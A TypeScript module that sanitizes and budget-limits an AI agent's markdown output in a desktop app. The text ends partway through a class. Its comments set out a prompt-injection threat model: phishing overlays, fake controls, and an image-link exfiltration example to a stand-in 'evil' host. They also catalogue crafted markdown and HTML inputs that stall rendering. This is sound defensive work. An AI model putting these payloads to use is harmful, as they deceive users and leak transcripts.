import DOMPurify from "dompurify";
import { Lexer, Marked, Renderer, Tokenizer, type Tokens, type TokensList } from "marked";
import { currentLang, tt } from "../i18n";

// Agent output is untrusted (prompt-injected repos / web pages can steer it),
// and the webview can reach every Tauri command — so rendered markdown must
// never carry script, event handlers, or auto-loading remote resources.
//
// It must not carry the app's own hooks either. marked passes raw HTML
// through, so an agent could write `class="fixed inset-0 z-50"` (a phishing
// overlay over the whole window), a fake `.code-open` / `.code-copy` span
// (any click → preview_html / clipboard), `role="dialog"` (keeps the in-app
// browser hidden, disables ⌘F), `id="…"` (clobbers ids the app looks up) or
// `data-tauri-drag-region`. Everything marked emits is therefore sanitized
// with the AGENT_ATTRS allow-list and nothing else — no element is exempt.
//
// The fenced-code controls need class / role / tabindex, so their markup
// never meets the HTML parser next to agent text: marked leaves an inert
// text placeholder per block, and only after sanitizing are the
// placeholders swapped for elements built with DOM calls (text always as
// text). An earlier version emitted the controls from marked with a secret
// mark attribute that unlocked those attributes — an agent tag left
// unclosed before a fenced block (`<div class="fixed …"`, blank line, code)
// swallowed the renderer's start tag, mark included, and kept its own class.

/** Attributes agent HTML may keep: links, table layout, list numbering,
 *  <details open>, <time datetime>, language/direction hints. */
export const AGENT_ATTRS = [
  "href",
  "title",
  "align",
  "valign",
  "colspan",
  "rowspan",
  "scope",
  "headers",
  "start",
  "reversed",
  "type",
  "open",
  "datetime",
  "lang",
  "dir",
];

/** fenced blocks longer than this render collapsed (see .code-block[data-long]) */
const LONG_LINES = 20;

/** A fenced (or indented) code block, lifted out of marked's output. */
export type CodeBlock = { text: string; lang: string };

// Placeholder = private-use delimiters around a per-launch nonce and the
// block's index. It is plain text to every parser; the nonce only keeps a
// look-alike in agent text from being taken for one (a match would at most
// repeat a code block of the same message — the placeholder unlocks nothing).
const OPEN = "\uE000";
const CLOSE = "\uE001";
const NONCE = (() => {
  const b = new Uint8Array(8);
  crypto.getRandomValues(b);
  return Array.from(b, (x) => x.toString(16).padStart(2, "0")).join("");
})();
const PLACEHOLDER = new RegExp(`${OPEN}${NONCE}:(\\d{1,6})${CLOSE}`, "g");

/** the blocks of the parse in progress (marked.parse is synchronous) */
let pending: CodeBlock[] = [];

// images render as plain links: a remote <img> would fire a request with no
// click (`![](https://evil/?d=<transcript>)` exfiltration)
/** A link to one of the agent's files (`[chart](index.html)`, `file:///…/x.svg`)
 *  becomes this address, which the sanitizer keeps (it is https) and the chat's
 *  click handler turns back into a path: the editor opens it, an .html file
 *  goes to the system browser (open_session_html checks it is the session's). */
export const FILE_LINK = "https://file.renviel.invalid/";

/** the path a local link points at, or null for a web / mail / in-page link */
export function localLinkPath(href: string): string | null {
  const h = href.trim();
  if (!h || h.startsWith("#") || h.startsWith("//")) return null;
  if (/^file:/i.test(h)) {
    try {
      return decodeURIComponent(new URL(h).pathname).replace(/^\/([A-Za-z]:\/)/, "$1");
    } catch {
      return null;
    }
  }
  // a scheme (https:, mailto:, javascript:, C: excepted) is not a local file
  if (/^[a-z][a-z0-9+.-]*:/i.test(h) && !/^[A-Za-z]:[\\/]/.test(h)) return null;
  try {
    return decodeURIComponent(h.split(/[?#]/)[0]);
  } catch {
    return h.split(/[?#]/)[0];
  }
}

/** the path behind a FILE_LINK address, else null */
export function fileLinkPath(href: string): string | null {
  if (!href.startsWith(FILE_LINK)) return null;
  try {
    return new URL(href).searchParams.get("p");
  } catch {
    return null;
  }
}

// marked's GFM url rule is `^(www.|http://…)…|^<email>`, tried at nearly
// every inline token. JavaScriptCore (the macOS webview) doesn't anchor that
// alternation: each miss scans the rest of the paragraph, so 100 KB of `a! `
// took about 8 s there (25 ms in V8). These two hold exactly where the rule
// matches at the start, so a miss is answered without running it.
const URL_HEAD = /^(?:(?:ftp|https?):\/\/|www\.)[a-z0-9-]/i;
const EMAIL_HEAD = /^[a-z0-9._+-]+@[a-z0-9_-]+(?:\.[a-z0-9_-]*[a-z0-9])+(?![-_])/i;
/** whether marked's GFM url rule matches at the start of `src` */
export const urlStartsHere = (src: string) => URL_HEAD.test(src) || EMAIL_HEAD.test(src);

// marked 15 tokenizes an emphasis span's inner text again (masking its
// escapes, tags, code spans and links again too), so text nested d deep is
// worked over d times: 20 KB nested 1,000 deep around 7,000 `\!` took
// 8.7 s in Node and 6.9 s in JavaScriptCore (with marked's own masks, which
// copied the text per mask: see "marked's masks"). Which delimiter runs pair, and
// so how deep a text really nests, follows CommonMark's flanking rules, the
// rule of 3 and marked's own scan; a counting model of it in markdownRisk
// was bypassed by runs that can both open and close (`**` between letters
// or next to a zero-width space). So the depth is capped where marked
// recurses instead: past EMPHASIS_DEPTH levels the delimiters stay text.
/** emphasis levels (`em` or `strong`, `***` is two) marked may nest */
export const EMPHASIS_DEPTH = 6;
let emphasisDepth = 0;
const markedEmStrong = Tokenizer.prototype.emStrong;
const markedTable = Tokenizer.prototype.table as (this: unknown, src: string) => Tokens.Table | undefined;
const markedLheading = Tokenizer.prototype.lheading;
const markedBlockquote = Tokenizer.prototype.blockquote;
const markedList = Tokenizer.prototype.list;

// Backstops. The cost model below (markdownRisk) is a fast pre-filter, and
// it kept being bypassed: new shapes it priced too low kept turning up. The
// limits below (depth, time, and the two sizes after them) apply whatever
// the model says; past any of them, marked throws a RangeError, which
// renderSafe catches (and markdownRisk, in its own block pass: "blocks"),
// so the message shows as plain text. They bound what they count, not every
// cost: see "Time" and "Size" for what runs unchecked.
//
// Nesting: marked's blockquote tokenizer lexes a quote's lines and, when a
// lazy line follows a nested quote, lexes the rest again through
// `this.blockquote(newText)` from inside itself, once per such line (a list
// through `this.list`), so `">> a\nb\n"` × 14,000 recursed 14,000 deep:
// 4.8 s and a stack overflow in Node, 60 s in JavaScriptCore. Every
// blockquote and list tokenizer call, nested or re-lexed, counts one level
// here; a call made while more than BLOCK_DEPTH are running throws, so
// quotes and lists render nested BLOCK_DEPTH deep and no deeper (each call
// counts before marked's rule is tried: the innermost level's content tries
// both rules once more).
/** how deep quotes and lists may nest (blockquote / list tokenizer calls) */
export const BLOCK_DEPTH = 48;
let blockDepth = 0;
//
// Time: a deadline after a render starts, renderBudget(the text's length)
// ms: RENDER_BASE_MS plus RENDER_MS_PER_KB for each 1,000 characters (30 ms
// for a short reply, 230 ms at MD_LIMITS.chars). It grows with the length
// because an ordinary answer's cost does: on the dev Mac (M3 Pro) 95 KB of a
// dense table or of a 4-deep list takes 60-85 ms in WKWebView and in Edge,
// most of it DOMPurify, which needs the DOM and so the UI thread. A fixed
// 70 ms turned those plain on the fastest machine; the slope leaves them
// 2.4-3.4 times their cost there, and a text that costs more than that for
// its length (only crafted ones did) ends at the deadline. renderMarkdown puts all of it under one: the guard's scans
// and its block pass, marked's lexer and parser, DOMPurify and the code
// blocks (renderRaw and the guard's own block pass, inlineUnits, start one
// when none is running). It is checked at every blockTokens / inlineTokens
// call (each list item, quote segment, paragraph, cell, emphasis span),
// every blockquote / list tokenizer call, every 16th anchored rule run
// (AtStart), every 16th block marked's parser renders (paragraph, heading,
// quote, list item, cell), every 64th line of the guard's scans, every 16th
// node DOMPurify visits and every code block built. Nothing is checked inside
// one tokenizer call, one regex run or one DOM call, so what runs past the
// deadline is the work between two checks: up to ~10 ms on the payloads
// measured, but nothing bounds it in general (a table's row padding ran
// 8.5 s in one call until TABLE_CELLS capped it). Unchecked: the parse of
// marked's html into DOMPurify's inert document and the serialization of the
// result, linear in the html once a `dir` that may be `auto` is kept out of
// it (see "Size"), which the caps there keep to ~10 ms each. A text that reached the deadline is tried once more the next time it
// is drawn (a GC pause, a busy moment), then stays plain (renderMarkdown); an
// answer still streaming keeps the markdown it showed instead
// (renderMarkdownLive, StreamBody).
// `"> >\nx\n"` × 16,000 has no depth: each quote's rule read the rest of the
// message for a token of 4 characters (10 s in Node, 72 s in JavaScriptCore).
//
// The machine. Those ms are the dev Mac's (M3 Pro), where the densest 95 KB
// answers use a third of their budget; a Windows laptop on battery can be
// 3-5 times slower, and there they reached the deadline and stayed plain.
// So the budget is scaled by how much slower than the dev Mac this machine
// renders a fixed reference text (calibrationText, CALIBRATION_MS there),
// from 1 to MAX_SCALE: a crafted text still ends after the work the dev Mac
// does in its budget, and the densest ordinary ones keep their margin on a
// machine up to ~10 times slower. It is timed after the app's first render,
// in three rounds (2 s, 30 s, 2 min in) of three runs, and the best run ever
// counts (a cold JIT or a busy moment only slows a run down). Until then
// (and in Node), DEFAULT_SCALE.
/** the deadline of an empty text, ms (on the dev Mac) */
export const RENDER_BASE_MS = 30;
/** and what each 1,000 characters add to it, ms */
export const RENDER_MS_PER_KB = 2;
/** the most a slow machine's budget is scaled by */
export const MAX_SCALE = 4;
/** the scale before the machine is measured */
export const DEFAULT_SCALE = 2;
/** how much slower than the dev Mac this machine renders (calibrate) */
let machineScale = DEFAULT_SCALE;
/** how long the markdown of a text of `chars` characters may take, ms (a
 *  longer text than MD_LIMITS.chars is never parsed: it is plain at once) */
export function renderBudget(chars: number, scale = machineScale): number {
  return scale * (RENDER_BASE_MS + (RENDER_MS_PER_KB * Math.min(chars, MD_LIMITS.chars)) / 1000);
}
/** performance.now() past which marked stops; null while no render runs */
let deadline: number | null = null;
/** whether a render reached its deadline (renderMarkdown reads it) */
let overran = false;
let ruleRuns = 0;
function checkBudget(): void {
  if (deadline !== null && performance.now() > deadline) {
    overran = true;
    throw new RangeError("markdown: over the render's time budget");
  }
}
/** checkBudget at every 16th call (for steps that each cost little) */
function tick(): void {
  if (deadline !== null && (++ruleRuns & 15) === 0) checkBudget();
}
/** `fn` under a deadline `ms` from now, or under the one already running */
export function withBudget<T>(fn: () => T, ms: number): T {
  if (deadline !== null) return fn();
  deadline = performance.now() + ms;
  try {
    return fn();
  } finally {
    deadline = null;
  }
}
/** marked's own blockquote / list tokenizer, one level deeper */
function nested<T>(run: () => T): T {
  checkBudget();
  if (blockDepth > BLOCK_DEPTH) throw new RangeError(`markdown: quotes and lists nested past ${BLOCK_DEPTH}`);
  blockDepth++;
  try {
    return run();
  } finally {
    blockDepth--;
  }
}

// Size. Two things in marked's output are not bounded by the input's size,
// and neither runs a budget check while it grows (one tokenizer call, one
// renderer call):
// - a table: marked's rule pads every row to the header's column count and
//   lexes each cell, in one call. A header of 5,000 columns over 20,000
//   one-character lines (60 KB) ran 8.5 s in JavaScriptCore and ran Node out
//   of memory; 300 × 3,000 (7.2 KB) lexed in 0.3 s and made 9 MB of html
//   that took ~3 s in DOMPurify and insertion (Chrome). Cells are counted where
//   marked's rule lexes them, per lexer (the guard's block pass and the
//   render each have their own), and a cell past TABLE_CELLS throws.
// - a link definition is copied into every `[x]` that uses it: one 20 KB
//   URL used 19,000 times (96 KB) made 380 MB of html in ~0.2 s. Each link's
//   html (and an image's, which renders as a link) is added to a running
//   total; past HTML_MAX it throws, and so does a whole output over it.
// Both throw a RangeError, so the message is plain.
//
// What the webview does with the html (WKWebView on macOS 26, M3 Pro, and
// Edge, WebView2's engine). DOMPurify parses it into an inert document, which
// is not checked, then visits every node, which is: ~0.7–1 µs a node for
// marked's own elements. The agent's raw HTML can cost far more: 8,000
// `<!-- a -->` blocks took 0.16–0.7 s, 11,000 `a<!---->` 1.8 s to parse and
// 3.6 s in DOMPurify, 33,000 unknown `<x>` (removed, their content kept, so
// copied once per level) 1.4–2.8 s, 500 unclosed `<div>` over 13,500
// paragraphs 107 ms to parse in Edge (its parser checks the stack of open
// elements at each new one). What costs is counted, not every tag: past
// RAW_HTML_COSTLY comments, `<!…>` / `<?…>` and start tags of elements the
// sanitizer removes (anything not in KEPT_TAGS), past RAW_HTML_ITEMS raw
// `<li>`, RAW_HTML_RULES `<hr>` or RAW_HTML_TABLE table parts, or past
// RAW_HTML_DEPTH raw elements open at once (RawNesting), the agent's raw HTML
// renders as text from that tag to the end of the message, closing tags too.
// The elements DOMPurify keeps cost what marked's own do (~1 µs a node, under
// the deadline), so a Dependabot body of 800 `<li><a>` or a table of `<kbd>`
// keys renders: a cap of 500 `<` of any kind turned those into tag soup.
// Some costs come from one tag, so no count bounds them: a `dir` that may be
// `auto` (or `<bdi>`) makes the parse itself quadratic, and is cut at once
// (sameDirection); an inline element left open around marked's blocks
// (`<span>` before 32,000 paragraphs: 1.06 s to insert in WKWebView) is
// counted per block whose parent it is (marked's or the agent's raw ones,
// a raw one past a cut too, as the paragraph of text it then becomes;
// the items of one list inside it cost what they cost anywhere; a `<b>`,
// `<a>`, `<i>`… a paragraph's, item's or heading's end closed too, as
// marked's `\n` after that end opens it again around what follows:
// `Use <b>bold` then 32,000 paragraphs, 1.0 s): past RAW_HTML_WRAPPED a
// raw one is cut as above and one of marked's makes the message plain; an element DOMPurify removes around many blocks is
// handled by its hook (hoistContent), and wraps nothing.
// Text inside many nested inline elements is slow to lay out (500 `<b>`
// around 95 KB: 1.2–2.2 s in WKWebView, 32 of them 15 ms): more than
// INLINE_DEPTH throws (inlineDepth, after DOMPurify). The insertion of the
// result (the chat's, after renderMarkdown) grows with the square of a
// list's items and of the message's rules in WebKit: 8,000 items 0.85 s,
// 24,000 3.4 s, 19,000 numbered 6.4 s; 8,000 `---` 0.9 s, 19,000 5.6 s. A
// list past LIST_ITEMS items, a message past RULES rules or past CODE_BLOCKS
// code blocks (each is built with its controls: 12,400 empty fences made
// 5.7 MB of html) throws.
// Not bounded here: the layout of long text as such (99 KB of `[见` takes
// ~0.25 s in Edge, plain or nested). Nesting itself no longer adds to it:
// past six quotes and lists the chat indents no further (styles.css,
// .msg-body), where 40 nested lists had taken the text's width to nothing
// (6.7 s in Edge for that text, a character per line).
/** table cells, padding included, one lexer may make (one message's pass) */
export const TABLE_CELLS = 20_000;
/** characters of html marked may make for one message */
export const HTML_MAX = 300_000;
/** the agent's raw comments, `<!…>` / `<?…>` and start tags of elements
 *  the sanitizer removes (not KEPT_TAGS) one message may pass on */
export const RAW_HTML_COSTLY = 500;
/** raw `<li>` in one message (WebKit lays a list out in squared time) */
export const RAW_HTML_ITEMS = 2_000;
/** raw `<hr>` in one message (the same for rules) */
export const RAW_HTML_RULES = 500;
/** raw `<table>`, `<tr>`, `<td>`… in one message */
export const RAW_HTML_TABLE = 4_000;
/** blocks (marked's or raw) one message may open right inside the agent's
 *  inline elements (RawNesting.wrapCheck): 4,000 paragraphs in a `<span>`
 *  insert in 32 ms in WKWebView (M3 Pro), 14 ms without it; 8,000 in 95 */
export const RAW_HTML_WRAPPED = 4_000;
/** the agent's raw elements open at once (RawNesting) */
export const RAW_HTML_DEPTH = 16;
/** items in one list */
export const LIST_ITEMS = 2_000;
/** thematic breaks (`---`) in one message */
export const RULES = 500;
/** code blocks in one message */
export const CODE_BLOCKS = 2_000;
/** inline elements (`<b>`, `<span>`, `<q>`…) nested in one another */
export const INLINE_DEPTH = 32;
const tableCells = new WeakMap<object, number>();
/** characters of link html made by the running renderRaw */
let linkHtml = 0;
/** the raw elements it left open (RawNesting; null: no `<` in its text) */
let raw: RawNesting | null = null;
/** whether its raw HTML went over a cap: the rest renders as text */
let rawOff = false;
/** rules the running renderRaw made */
let rules = 0;
function grown(html: string): string {
  linkHtml += html.length;
  if (linkHtml > HTML_MAX) throw new RangeError(`markdown: html past ${HTML_MAX} characters`);
  return html;
}

// The agent's raw elements, as the browser's parser nests them: a model of
// the HTML standard's stack of open elements and its "in body" rules, fed
// the agent's raw tags (each html token) and marked's own around them
// (paragraphs, headings, quotes, lists and items, tables and cells,
// emphasis, links: `contained`). It counts from above: the depth may come
// out higher than the browser's, never lower. So:
// - every `<` + letter counts as an opening tag, wherever it stands (in an
//   attribute or a comment too); only a real one (read with the standard's
//   tokenizer states: tags, attribute names and values, comments,
//   `<textarea>` and the other raw-text elements) closes anything, and one
//   that isn't real is never found by a closing tag;
// - where the tokenizer's state can't be known here (a raw token ended
//   inside a tag or a comment, `<script>`, `<plaintext>`, `<svg>`, `<math>`)
//   nothing closes any more in that message;
// - a closing tag, or an opening one that closes another (`<p>`, `<li>`,
//   `<button>`, a block closing a `<p>`, a cell closing a cell), acts where
//   the standard says it does, and does nothing where the model is unsure
//   (a misnested formatting end only ends its own element; `<table>` closes
//   no `<p>`); an end tag the standard reads as "any other end tag"
//   (`</option>`, `</td>` outside a table…) stops at the first special
//   element, and `</form>` takes the form out alone;
// - what the parser ignores in body opens nothing (`<html>`, `<head>`,
//   `<body>`, the table parts outside a table), and what it adds unasked is
//   added (a `<td>` right in a `<table>` opens a `<tbody>` and a `<tr>`
//   first), and a `<table>` in a table's own context (not in a cell) ends
//   the open table first. A model that pushed `<td>` outside a table and
//   let its `</td>` close everything above it read `<td>` + 15
//   `<blockquote>` + `</td>` as 0 deep, where the browser nests the quotes
//   (436 deep after 29 lines); one that kept a table open after
//   `<table><table></table>` did the same with the `<td>` after it.
// The depth is that of the elements the agent's markup opened, with
// marked's own once their end is past and they are still open (an agent
// `<button>` keeps a paragraph's `</p>` from closing it). `Option<T>` in 20
// paragraphs is 1 deep (each `</p>` closes it), an unclosed `<div>` per
// paragraph adds one each. Formatting elements (`<b>`, `<a>`…) stay counted
// past a block's end, as the browser opens them again in the next one.
// DOMPurify's document has scripting off, so `<noscript>` holds markup there.
const SET = (s: string) => new Set(s.split(" "));
/** elements without content (an opening tag opens nothing) */
const VOID_TAGS = SET("area base basefont bgsound br col embed frame hr image img input keygen link meta param source track wbr");
/** the "formatting" elements: popped at a block's end, opened again after */
const FORMATTING = SET("a b big code em font i nobr s small strike strong tt u");
/** the standard's "special" elements, and the others its "in body" rules
 *  treat apart (counted as special: a search stops at more, never fewer) */
const SPECIAL = SET(
  "address applet area article aside base basefont bgsound blockquote body br button caption center col colgroup dd details dialog dir div dl dt embed fieldset figcaption figure footer form frame frameset h1 h2 h3 h4 h5 h6 head header hgroup hr html iframe img input keygen li link listing main marquee menu meta nav noembed noframes noscript object ol optgroup option p param plaintext pre rb rp rt rtc script search section select source style summary table tbody td template textarea tfoot th thead title tr track ul wbr xmp math svg",
);
/** where the search for an element "in scope" stops (the foreign
 *  integration points are left to LOSES_STATE; `title` stops it too) */
const IN_SCOPE = SET("applet caption html table td th marquee object template title math svg");
const IN_TABLE_SCOPE = SET("html table template");
/** opening one closes a `<p>` that is open in button scope (not `<table>`:
 *  DOMPurify's document is in quirks mode, where it doesn't) */
const P_CLOSERS = SET(
  "address article aside blockquote center details dialog dir div dl dd dt fieldset figcaption figure footer form h1 h2 h3 h4 h5 h6 header hgroup hr li listing main menu nav ol p plaintext pre search section summary ul xmp",
);
/** their content is text up to their own closing tag (not `<noscript>`'s:
 *  with scripting off it is markup) */
const RAW_TEXT = SET("textarea title style xmp iframe noembed noframes");
/** after these the tokenizer's state is not known here */
const LOSES_STATE = SET("script plaintext svg math");
const HEADINGS = SET("h1 h2 h3 h4 h5 h6");
/** end tags "in body" acts on when one of their name is in scope; the rest
 *  (but formatting ones, `p`, `li`, headings, `form` and the table parts)
 *  are "any other end tag", which stops at the first special element */
const SCOPED_END = SET(
  "address applet article aside blockquote button center dd details dialog dir div dl dt fieldset figcaption figure footer header hgroup listing main marquee menu nav object ol pre search section select summary ul",
);
/** the parts of a table: "in body" ignores their start tags, and their end
 *  tags act only in a table */
const TABLE_PARTS = SET("caption col colgroup tbody td tfoot th thead tr");
const isCell = (n: string) => n === "td" || n === "th";
const isSection = (n: string) => n === "tbody" || n === "thead" || n === "tfoot";
/** start tags "in body" ignores, or only takes attributes from */
const IGNORED_START = SET("html head body frame");
/** The elements the sanitizer keeps (DOMPurify's default HTML list less
 *  PURIFY_CFG.FORBID_TAGS) that cost what marked's own elements cost. A
 *  start tag of any other counts toward RAW_HTML_COSTLY (`<ruby>` too:
 *  4,000 of them took 0.63 s to lay out in WKWebView); `li`, `hr` and the
 *  table parts have caps of their own. Checked against DOMPurify in the real
 *  engine (src/markdown-webview.test.mjs). */
export const KEPT_TAGS = SET(
  "a abbr acronym address article aside b bdi bdo big blink blockquote br caption center cite code col colgroup data dd del details dfn dir div dl dt em figcaption figure font footer h1 h2 h3 h4 h5 h6 header hgroup hr i ins kbd li main mark menu nav nobr ol p pre q s samp search section small spacer span strike strong sub summary sup table tbody td tfoot th thead time tr tt u ul var wbr",
);
/** Every element DOMPurify keeps (its default HTML list, 3.5.0, less
 *  PURIFY_CFG.FORBID_TAGS): KEPT_TAGS and the ones that count toward
 *  RAW_HTML_COSTLY. Any other is removed, its content moved up, so it wraps
 *  nothing (RawNesting.wrapCheck). Checked against DOMPurify's own list
 *  (src/markdown-guard.test.ts) and in the real engine. */
export const PURIFY_KEPT = new Set([
  ...KEPT_TAGS,
  ...SET("body content datalist decorator element fieldset head html label legend menuitem meter optgroup option output progress rp rt ruby shadow track"),
]);
/** Attributes that cost nothing in the parse: the ones the sanitizer keeps
 *  (`dir` apart: see sameDirection) and a few it drops that READMEs are full
 *  of. A start tag with any other counts toward RAW_HTML_COSTLY: the parse
 *  sees every attribute before DOMPurify drops it, and some cost there
 *  (6,000 `<details name="a" open>` took 0.26 s to parse in WKWebView, each
 *  one closing the others of its group). */
const FREE_ATTRS = new Set([...AGENT_ATTRS.filter((a) => a !== "dir"), "width", "height", "alt", "class", "id", "style"]);
/** whether a `dir` value is a plain direction. Any other (`auto`, an
 *  entity) may be `auto`, which makes the browser work the element's text
 *  direction out again whenever something is added inside it: one
 *  `<div dir="auto">` or `<bdi>` around 12,000 paragraphs took 2.6 s to
 *  parse, before DOMPurify, and as long again in it. */
const sameDirection = (v: string) => /^(?:ltr|rtl)$/i.test(v);
/** what a browser lays out as a block by default (no style or class
 *  survives the sanitizer, so the default is what applies) */
const BLOCK_TAGS = new Set(
  "ADDRESS ARTICLE ASIDE BLOCKQUOTE CAPTION CENTER COL COLGROUP DD DETAILS DIR DIV DL DT FIELDSET FIGCAPTION FIGURE FOOTER H1 H2 H3 H4 H5 H6 HEADER HGROUP HR LEGEND LI MAIN MENU NAV OL P PRE SECTION SUMMARY TABLE TBODY TD TFOOT TH THEAD TR UL".split(
    " ",
  ),
);
const isBlock = (n: string) => BLOCK_TAGS.has(n.toUpperCase());
/** what a table in a table's own context (not in a cell) ends first */
const TABLE_CONTEXT = SET("table caption colgroup tbody tfoot thead tr td th template");
const isAlpha = (c: number) => (c | 0x20) >= 0x61 && (c | 0x20) <= 0x7a;
const isHtmlSpace = (c: number) => c === 0x20 || c === 0x09 || c === 0x0a || c === 0x0c || c === 0x0d;
/** a tag name, as the tokenizer reads it: up to a space, `/` or `>` */
const TAG_NAME = /[A-Za-z][^\t\n\f\r />]*/y;
function tagName(html: string, at: number): string {
  TAG_NAME.lastIndex = at;
  return (TAG_NAME.exec(html)?.[0] ?? "").toLowerCase();
}
/** The tag whose name ends at `i`, read with the standard's attribute states
 *  (a quote opens a value only after `=`): where it ends (after its `>`, or
 *  -1 when `html` ends first) and its attributes, names in lower case with
 *  their values as written (entities not decoded; a later one of the same
 *  name included, though the browser keeps the first). */
export function readTag(html: string, i: number): { end: number; attrs: [string, string][] } {
  const attrs: [string, string][] = [];
  let st: "name" | "attr" | "after" | "value" | "dq" | "sq" | "unq" = "name";
  let from = i;
  const named = (to: number) => attrs.push([html.slice(from, to).toLowerCase(), ""]);
  const valued = (to: number) => {
    const last = attrs.at(-1);
    if (last) last[1] = html.slice(from, to);
  };
  for (; i < html.length; i++) {
    const c = html.charCodeAt(i);
    switch (st) {
      case "name": // before an attribute's name, after a value or a `/`
      case "after": // after an attribute's name
        if (c === 0x3e) return { end: i + 1, attrs };
        if (st === "after" && c === 0x3d) st = "value";
        else if (!isHtmlSpace(c) && c !== 0x2f) {
          st = "attr";
          from = i;
        }
        break;
      case "attr":
        if (c === 0x3e || c === 0x3d || isHtmlSpace(c) || c === 0x2f) named(i);
        if (c === 0x3e) return { end: i + 1, attrs };
        if (c === 0x3d) st = "value";
        else if (isHtmlSpace(c)) st = "after";
        else if (c === 0x2f) st = "name";
        break;
      case "value": // before a value
        if (c === 0x3e) return { end: i + 1, attrs };
        if (c === 0x22) st = "dq";
        else if (c === 0x27) st = "sq";
        else if (!isHtmlSpace(c)) st = "unq";
        from = st === "unq" ? i : i + 1;
        break;
      case "dq":
      case "sq":
        if (c === (st === "dq" ? 0x22 : 0x27)) {
          valued(i);
          st = "name";
        }
        break;
      case "unq":
        if (c === 0x3e || isHtmlSpace(c)) valued(i);
        if (c === 0x3e) return { end: i + 1, attrs };
        if (isHtmlSpace(c)) st = "name";
        break;
    }
  }
  return { end: -1, attrs };
}
/** where the tag whose name ends at `i` ends (readTag) */
export function tagEnd(html: string, i: number): number {
  return readTag(html, i).end;
}

/** one element of the model's stack */
interface Open {
  name: string;
  /** marked's own, its end not reached yet: not counted */
  live: boolean;
  /** a tag-like text that may not be a tag: counted, never found by name */
  fake: boolean;
}

/** what one message's raw HTML has used of the caps that count */
interface RawCounts {
  /** comments, `<!…>` / `<?…>`, start tags not in KEPT_TAGS (RAW_HTML_COSTLY) */
  costly: number;
  /** `<li>` (RAW_HTML_ITEMS) */
  items: number;
  /** `<hr>` (RAW_HTML_RULES) */
  rules: number;
  /** `<table>` and its parts (RAW_HTML_TABLE) */
  table: number;
  /** blocks opened right inside the agent's inline elements (RAW_HTML_WRAPPED) */
  wrapped: number;
}

/** an attribute `dir=` or a tag `<bdi` in a message (RawNesting's `strict`) */
const STRICT_TEXT = /(?:^|[\s/"']|\][(:]\s*<?)dir\s*=|<bdi(?![^\t\n\f\r />])/i;

/** STRICT_TEXT in `text` as marked writes it: a backslash before ASCII
 *  punctuation is an escape marked drops (in text, in a link's address or
 *  title, in an image's alt), so `dir\=auto` writes `dir=auto`. Every such
 *  backslash goes (an escaped one too: more matches, never fewer). */
function strictIn(text: string): boolean {
  return STRICT_TEXT.test(text.replace(/\\(?=[!-/:-@[-`{-~])/g, ""));
}

type WrittenTok = { type: string; raw: string; tokens?: WrittenTok[]; items?: WrittenTok[] };

/** The text of marked's block tokens with each code block (a quote's or a
 *  list item's too) left out, a `\n` in its place and around a container
 *  that held one; null when there is none (the tokens' text is the
 *  message's). Linear in the text, times the nesting (BLOCK_DEPTH). */
function withoutCode(tokens: WrittenTok[]): string | null {
  let parts: string[] | null = null;
  for (let k = 0; k < tokens.length; k++) {
    const t = tokens[k];
    let inner: string | null = null;
    if (t.type === "code") inner = "";
    else if (t.type === "list" && t.items) inner = withoutCode(t.items);
    else if ((t.type === "blockquote" || t.type === "list_item") && t.tokens) inner = withoutCode(t.tokens);
    if (inner === null) {
      parts?.push(t.raw);
      continue;
    }
    parts ??= tokens.slice(0, k).map((u) => u.raw);
    parts.push(`\n${inner}\n`);
  }
  return parts && parts.join("");
}

/** The addresses and titles of a message's link reference definitions, as
 *  marked writes them into `href="…"` / `title="…"`, a `\n` before each. */
function defsWritten(links: TokensList["links"] | undefined): string {
  return Object.values(links ?? {})
    .map((l) => `\n${l.href ?? ""}\n${l.title ?? ""}`)
    .join("");
}

/** The model of one message's stack of open elements (see above). */
export class RawNesting {
  private stack: Open[] = [];
  /** marked's elements being rendered, innermost last (null: not opened,
   *  its start tag was text to the browser) */
  private marked: (Open | null)[] = [];
  /** inside `<textarea>`, `<title>`…: only its own closing tag counts */
  private rawText: string | null = null;
  /** the tokenizer's state is not known: nothing closes any more */
  private lost = false;
  /** what the raw HTML taken so far used (see "Size") */
  readonly counts: RawCounts = { costly: 0, items: 0, rules: 0, table: 0, wrapped: 0 };
  /** Formatting elements a block's end popped that the browser has not
   *  opened again yet. The parser opens them again ("reconstructs the
   *  active formatting elements") at the next character, whitespace
   *  included, or start tag other than a block's, where the stack is then:
   *  until one comes a block start leaves them out (it opens in their
   *  parent, and its own text opens them inside it). marked writes a `\n`
   *  after every block's end, so after one of marked's blocks none is left
   *  (exit): `Use <b>bold` then 32,000 paragraphs put them all in the `<b>`
   *  (1.0 s to insert in WKWebView). Only raw HTML with no character
   *  between a block's end and the next block's start keeps one here. */
  private reopened = new Set<Open>();
  /** The message has an attribute `dir=` or a tag `<bdi` in it: where the
   *  tokenizer's state is lost, an attribute or a tag made of marked's
   *  markup and the agent's text may be one, so the raw HTML stops there.
   *  An attribute's name starts only after whitespace, `/` or a closing
   *  quote (a link's address comes right after marked's `href="`: one
   *  that starts with `dir` is a local path, a FILE_LINK, but it counts
   *  anyway), and a tag's name right after `<` (marked never writes `<`
   *  before the agent's text), so `subdirectory`, `out_dir =`, `--outdir=`
   *  or `mkdtemp(dir=…)` in ordinary text don't turn it on (they cut every
   *  streamed frame that ended inside a tag). (marked writes neither; an
   *  attribute's name is never made of entities, and a `dir` with no `=`
   *  after it has no value.) Only text marked writes into the html counts:
   *  a code block's never reaches it (see `narrow`). */
  private strict: boolean;

  /** `text`: the message's markdown (what may turn up once lost) */
  constructor(text = "") {
    this.strict = strictIn(text);
  }

  /** Once marked has read the message: `written`, the message without its
   *  fenced and indented code blocks (withoutCode). A code block is a
   *  placeholder in the html and is built with DOM calls after sanitizing
   *  (buildCodeBlock), so its text never meets the HTML parser and can
   *  make no attribute: `dir = Path("build")` in a Python block, `local
   *  dir=$1` or `dir="$(mktemp -d)"` in a shell one, `const dir =` in a
   *  script turned the strict cut on (every streamed frame that ended
   *  inside a tag showed it as text, an `<svg>` after one cut the rest). A
   *  code span's text is written into the html, so it stays in. */
  narrow(written: string): void {
    if (this.strict) this.strict = strictIn(written);
  }

  /** elements open that count (the agent's, and marked's past their end) */
  get depth(): number {
    let n = 0;
    for (const e of this.stack) if (!e.live) n++;
    return n;
  }

  /** the names on the stack, outermost first (for the tests) */
  get names(): string[] {
    return this.stack.map((e) => e.name);
  }

  /** marked's start tag of `tag` (`p`, `h2`, `blockquote`, `ul`, `li`,
   *  `table`, `td`, `em`, `a`…) */
  enter(tag: string): void {
    if (this.rawText !== null) {
      this.marked.push(null);
      return;
    }
    const e: Open = { name: tag, live: true, fake: false };
